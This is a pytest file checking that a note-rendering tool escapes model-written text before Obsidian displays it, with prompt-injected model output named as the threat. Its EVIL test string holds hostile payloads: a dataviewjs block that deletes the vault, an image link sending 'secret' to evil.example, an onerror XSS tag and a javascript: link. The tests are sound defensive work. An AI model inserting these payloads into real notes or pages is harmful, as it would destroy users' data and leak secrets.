"""S-1 (security review, must-fix): model free text is rendered inert in the review card.
Title, claim, counter-evidence and quotes may come from a prompt-injected model or from a
pasted page inside a transcript. None of it may become code, an embed or a remote load
when Obsidian renders the note. Written before the fix."""
from __future__ import annotations

import re
import sys
from pathlib import Path

import yaml

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from dream import gates  # noqa: E402

EVIL = ("Fine title\n```dataviewjs\napp.vault.delete()\n```\n"
        "![](https://evil.example/?d=secret) <img src=x onerror=alert(1)> `$= dv.pages()` "
        "[[Private Note]] %%hidden%% {{tp.file}} <% tp.system %> [x](javascript:alert(1))")


def card(**over):
    cand = {"title": "Planning note is out of date", "kind": "correction", "target": "20-Projects/N.md",
            "claim": "The note says X.", "evidence": [{"chunk_id": "a1b2c3d4e5f60718",
                                                      "quote": "Exact text copied from the transcript, forty plus."}],
            "counter_evidence": "Maybe a suggestion.", "apply_action": "flag-only",
            "source_transcript": "Conversations/x.md"}
    cand.update(over)
    note = gates.render_note(cand, "2026-12-07")
    _, fm, body = note.split("---\n", 2)
    return yaml.safe_load(fm), body


def assert_inert(body):
    assert "```" not in body
    assert not re.search(r"(?<!\\)`", body), "unescaped backtick"
    assert not re.search(r"(?<!\\)!(?<!\\)\[", body.replace("!\\[", "")), "image embed"
    assert "<" not in body, "raw HTML / Templater"
    assert not re.search(r"(?<!\\)\[(?<!\\)\[", body), "wikilink"
    assert "%%" not in body and "{{" not in body
    assert "](" not in body.replace("\\](", ""), "markdown link"


def test_evil_claim_is_inert_and_one_line():
    _, body = card(claim=EVIL)
    assert_inert(body)
    claim_section = body.split("## The claim\n", 1)[1].split("\n## ", 1)[0].strip()
    assert "\n" not in claim_section


def test_evil_title_is_inert_everywhere():
    fm, body = card(title=EVIL)
    assert_inert(body)
    assert "\n" not in fm["title"] and "```" not in fm["title"]
    assert body.startswith("# ") and body.splitlines()[0].count("#") == 1


def test_evil_counter_evidence_and_quote_are_inert():
    _, body = card(counter_evidence=EVIL, evidence=[{"chunk_id": "a1b2c3d4e5f60718", "quote": EVIL}])
    assert_inert(body)


def test_free_text_is_length_capped():
    fm, body = card(title="t" * 5000, claim="c" * 50000)
    assert len(fm["title"]) <= gates.MAX_TITLE
    assert max(len(line) for line in body.splitlines()) <= gates.MAX_TEXT + 50


def test_ordinary_text_reads_the_same():
    _, body = card(claim="The 2026-12-03 call settled on Y, not X.")
    assert "The 2026-12-03 call settled on Y, not X." in body
